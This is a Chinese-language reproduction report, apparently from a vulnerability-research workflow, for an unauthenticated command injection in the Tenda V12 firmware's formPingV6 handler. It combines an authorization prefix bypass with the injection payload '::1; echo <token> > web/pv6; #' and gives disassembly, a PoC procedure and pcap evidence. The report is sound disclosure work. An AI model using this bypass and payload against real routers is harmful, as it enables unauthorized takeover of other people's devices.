# VULN-v12-cmdi2-formpingv6 —— Tenda V12 V56.1.1.11 `/boaform/formPingV6` `pingV6Addr` 参数 OS 命令注入（未授权可达）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；MIPS32 大端 /
  uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（命令注入线）；本任务不是单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formPingV6`（boa `0x4b88f4`，
  URL `/boaform/formPingV6`）
- 触发：`POST /boaform/adminX/boaform/admin/formPingV6`（未授权，使用
  `REPORT-VULN-v12-misc-authbypass.md` 记录的 `auth_authorize` 前缀边界缺陷），
  `pingV6Addr=::1; echo <token> > web/pv6; #`
- 可观察现象（对照 → 触发）：
  - 对照：未授权 `POST /boaform/formPingV6`（普通路径，注入 payload 相同）→ `302` 到
    `/admin/login.asp`，handler 未执行，随后 `GET /pv6` 不含本次 token
  - 触发：未授权 `POST /boaform/adminX/boaform/admin/formPingV6`（同一 payload）→ `200`（空 body），
    随后登录后 `GET /pv6` → `200`，body 含本次 token
- 证据（本目录）：
  - `evidence/VULN-v12-cmdi2-formpingv6.pcap` —— 144 帧真实抓包（19,648 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-cmdi2-formpingv6.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 静态反汇编、pcap 逐流摘要、关键响应与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- **不需要**管理员会话：`formPingV6` 本身无任何认证检查，Boa 的授权门是唯一的拦路虎；普通路径
  `/boaform/formPingV6` 未登录时被 Boa 302 到 `/admin/login.asp`（对照），但走
  `/boaform/adminX/boaform/admin/formPingV6` 时 Boa 的 `auth_authorize` 在前缀边界处误判为已授权
  （`strncmp(path, "/boaform/admin", 14)==0` 且边界字符不是 `/` → 跳过 `/` 的超级管理员条目，返回 1），
  且 `handleForm()` 用 `strstr(path, "/boaform/admin/")` 取 handler 名，命中 `formPingV6` →
  **handler 在没有任何会话的情况下执行**。该路径缺陷的独立复现见 `REPORT-VULN-v12-misc-authbypass.md`。
- 需要的参数：表单字段 `pingV6Addr`（任意值；handler 不做任何校验）。
- 证据强度边界（如实）：
  - 本报告证明的是**注入的 shell 命令确实执行**：`pingV6Addr` 里的 `echo <token> > web/pv6`
    写进了 Boa 的 webroot 并从 HTTP 读回。
  - 未做：反弹 shell / 持久化 / 提权 / 设备重启后仍有副作用；输出通道用的是**已知路径写入**，
    不是命令输出回显（Boa 的响应是空的，见 §5.3 说明）。
  - 注入的 `ping6` 自身输出被重定向到 `/tmp/ping6.tmp`，而实验 chroot 根下**没有 `/tmp`**
    （只有 `/var/tmp`），因此重定向失败，handler 的 HTTP 响应为空；这不影响注入的 shell 命令执行
    （`;` 后的 `echo` 在 `ping6` 的参数解析失败后照样执行）。真实设备 rootfs 有 `/tmp`，
    `ping6` 的输出会被写入 `/tmp/ping6.tmp`，同样不改变注入结果。
- 未覆盖的路径：
  - 设备把该 handler 放到「未授权可达」的路径以外的部署方式（本镜像与原厂一致，直接触发）。
  - IPv4 版 `formPing`（同切片，另一 handler）走 `create_icmp_socket` / `gethostbyname` / `recvfrom` 的
    ICMP socket 直连实现，不经 shell，未发现命令注入，不在本报告范围。

## 3. 复现环境

- 镜像 digest：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，`docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'`
  自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 随机宿主端口，
  `docker port <name> 80/tcp` 现查；无额外权限）。就绪约 1–2 秒。
- 与真实设备的差异（仿真垫片；厂商 `boa` 原样未改，详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁；MIB 播种默认凭据 `admin`/`admin`。
     （本漏洞不依赖 MIB。）
  3. chroot 内没有 `/tmp`（`/tmp/ping6.tmp` 重定向失败）——只影响 handler 响应 body 为空。
  4. Boa 的 cwd 是 `/home/httpd`（chroot 内 `/home/httpd`），DocumentRoot `web`；注入的
     `echo ... > web/pv6` 落在 webroot，可用 `GET /pv6` 读回。这是 PoC 的证据回读通道。
- 默认凭据：`/etc/config_default.xml` 的 `SUSER_NAME=admin`、`SUSER_PASSWORD=admin`
  （已由镜像 entry 写入 MIB）。

## 4. 复现步骤（可重跑）

```bash
# 0) 起环境
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12b "$IMG"
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200（约 1–2 秒）

# 1) 抓包（macOS 手工流程；状态在 ~/.cache/vuln-repro-capture/<ID>）
bash $KIT/scripts/capture-pcap.sh start VULN-v12-cmdi2-formpingv6 --port $PORT --iface lo0 --max-secs 10
#    记下 STARTED 行的 nonce（本报告为 RV-846178c5a36078a5301bd408）

# 2) 跑 PoC（REPRO_NONCE 带进每个请求的 X-Repro-Nonce 头）
REPRO_NONCE=<nonce> python3 poc/vuln-v12-cmdi2-formpingv6.py --target "http://127.0.0.1:$PORT"
#    → 9 项 check 全 PASS，末行 REPRO_VERDICT: PASS ...

# 3) 停包并归档
bash $KIT/scripts/capture-pcap.sh stop VULN-v12-cmdi2-formpingv6 --summary
bash $KIT/scripts/capture-pcap.sh archive VULN-v12-cmdi2-formpingv6 \
     evidence/VULN-v12-cmdi2-formpingv6.pcap        # 与其它写者串行化（withlock）
bash $KIT/scripts/capture-pcap.sh discard VULN-v12-cmdi2-formpingv6

# 4) 动态验证 + 写回 MANIFEST（withlock 包住）
python3 coordination/withlock.py bash $KIT/scripts/repro-verify.sh \
     poc/vuln-v12-cmdi2-formpingv6.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-cmdi2-formpingv6 --nonce <nonce> --update-manifest
#    → REPRO_VERIFY: PASS
```

## 5. 判定依据（证据）

### 5.1 静态根因（厂商 `/bin/boa`，未改动；sha256 `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`）

`formPingV6`（`0x4b88f4`）：

```
0x4b8944  boaGetVar(req, "pingV6Addr", "")        # 读表单字段，无校验
0x4b8b14  snprintf(buf, 0x200,
            "ping6 -c 4 %s > /tmp/ping6.tmp 2>&1", pingV6Addr)
0x4b8b48  va_cmd("/bin/sh", 2, 1, "-c", buf)     # → /bin/sh -c "<拼好的命令行>"
```

用户输入直接落到 `/bin/sh -c` 命令行，`;`、`&&`、`|`、反引号、`$()` 全部可用，代码路径上没有任何
过滤/转义。`/bin/sh -c ping6 ...` 是 `va_cmd`（libmib）通向 shell 的少数路径之一（`va_cmd`/`do_cmd`
多数调用是 execve 直出，不经 shell；本 handler 走的是 `/bin/sh -c`）。

### 5.2 PCAP

- 文件：`evidence/VULN-v12-cmdi2-formpingv6.pcap`
- 帧数：144，字节数：19,648
- sha256：`a4d3295efe90f250fd840789d449701f87e04f10ec9a7b09f54600aa429ef638`
- 本次运行 nonce：`RV-846178c5a36078a5301bd408`（MANIFEST 的 `nonce` 字段；pcap 原始字节中
  出现 15 次——来自每个请求的 `X-Repro-Nonce` 头、payload 里的 token 和 `GET /pv6` 响应体，
  证明抓包来自本次 PoC 运行）
- 会话摘要（`tshark -q -z conv,tcp`：12 条 TCP 会话，各 12 帧；全为 127.0.0.1:56826）
- HTTP 请求/响应序列（`tshark -Y http.request/http.response`）：

| 帧 | 请求 | 响应码 | 说明 |
|---|---|---|---|
| 5 | POST `/boaform/admin/formLogout` | 200 (frame 9: 302) | 起始登出（保证未授权态） |
| 17 | GET `/easySet.html` | 302 | setup：未授权态确认 |
| 29 | POST `/boaform/formPingV6` | 302（frame 33） | **对照**：普通路径被 Boa 网关拦到 login |
| 41 | POST `/boaform/admin/formLogin` | 301 | 登录 admin/admin |
| 53 | GET `/pv6` | 200（frame 55） | pre-trigger：无本次 token（旧文件只含上一轮 token） |
| 65 | POST `/boaform/admin/formLogout` | 302（frame 69） | 恢复未授权态 |
| 89 | POST `/boaform/adminX/boaform/admin/formPingV6` | 200（frame 93） | **触发**：未授权、handler 执行，body 为空 |
| 101 | POST `/boaform/admin/formLogin` | 301 | 回读凭据 |
| 113 | GET `/pv6` | 200（frame 115） | **证据**：body 含本次 token |
| 125 | POST `/boaform/admin/formLogout` | 302（frame 129） | cleanup |
| 137 | GET `/easySet.html` | 302（frame 141） | cleanup 确认 |

（帧号/响应码为 tshark 逐字段读数；请求路径与 §4 的 PoC 顺序一致。）

### 5.3 关键响应

- 触发响应（frame 93）：`HTTP/1.0 200 OK`，空 body（`ping6` 的输出被重定向到 `/tmp/ping6.tmp`，
  chroot 无 `/tmp`，handler 的 `fopen` 失败导致空响应；handler 已执行，见注入命令的落盘效果）。
- 证据响应（frame 115）：`GET /pv6` → `HTTP/1.0 200 OK`，body 为写入的 token
  （pcap 抓包轮为 `RV-846178c5a36078a5301bd408`；`repro-verify.sh` 重跑轮为
  `RV-846178c5a36078a5301bd408-3f2570fe`，见 MANIFEST `evidence` 字段）。
- 注入 payload（PoC 构造）：`::1; echo <token> > web/pv6; #` →
  经 `snprintf` 后为 `ping6 -c 4 ::1; echo <token> > web/pv6; # > /tmp/ping6.tmp 2>&1`。
  `#` 注释掉尾部重定向，`echo` 落盘到 Boa cwd 的 `web/pv6`（webroot），`GET /pv6` 读回。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| setup | 登出后 `GET /easySet.html` | 302 → login | 302 `/admin/login.asp` |
| 对照（普通路径） | 未授权 `POST /boaform/formPingV6`，同 payload | 302 → login，handler 不执行 | 302 `/admin/login.asp`；`GET /pv6` 无本次 token |
| 登录 | `POST /boaform/admin/formLogin` admin/admin | 301 → easySet.html | 301 `/easySet.html` |
| pre-trigger | `GET /pv6` | 不含本次 token（唯一随机后缀） | 200，仅含上一轮 token，不含本轮 token |
| logout | `POST /boaform/admin/formLogout` | 302 | 302 `/admin/login.asp` |
| **触发** | 未授权 `POST /boaform/adminX/boaform/admin/formPingV6`，同上 payload | handler 执行（200），注入命令落盘 | 200（空 body）；随后 `GET /pv6` 200 含本轮 token |
| 证据 | 重新登录后 `GET /pv6` | 200 且 body 含本轮 token | 200，body = token |
| cleanup | 登出后 `GET /easySet.html` | 302 | 302 |

判定标准：**对照**（普通路径）被拦且不产生副作用，**触发**（前缀边界路径）在**无会话**状态下
让 handler 执行且注入的命令真实落盘 → PASS。`repro-verify.sh` 复核结论：`REPRO_VERIFY: PASS`
（9/9 checks，退出码 0）。

## 7. 没测 / 未成功的部分（如实边界）

- 未做 RCE 之后的提权/持久化/反弹连接验证；证据仅为「注入的 shell 命令写文件并从 HTTP 读回」。
- 未测真实硬件固件：仅实验镜像（qemu-mips-static + chroot）；与真机的差异见 §3。
- 未测 IPv4 版 `formPing` 的注入面：静态看其走 ICMP socket（`create_icmp_socket`/`recvfrom`），不经 shell，未逐路径动态验证。
- 本漏洞的触发依赖另一个独立缺陷（`auth_authorize` 前缀边界绕过，见
  `REPORT-VULN-v12-misc-authbypass.md`）才能做到**未授权**；若在修复了该绕过的设备上，
  同一注入仍需管理员会话（但漏洞本身仍在）。两个缺陷的判定分别独立：`authbypass` 的 PASS
  不依赖本报告，本报告的 PASS 也不否定绕过这一前置。
- 触发路径 `/boaform/adminX/boaform/admin/<handler>` 的具体 URL 形态是该绕过缺陷的一种表达；
  其它同义形态（如尾部多余字符）未逐一枚举。
- 报告中的帧号/响应码由 tshark 读取，未逐帧贴出全部 hexdump（pcap 原件随交付）。

## 8. 参考

- 同目录 `REPORT-VULN-v12-misc-authbypass.md`（未授权可达的前置：Boa `auth_authorize`
  前缀边界缺陷，`0x42122c`；`handleForm` `strstr(path, "/boaform/admin/")`，`0x42343c`）
- 同目录 `REPORT-CVE-2026-155218.md`（同一环境下另一条 `system()` 命令注入，种子）
- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；`boa` sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`
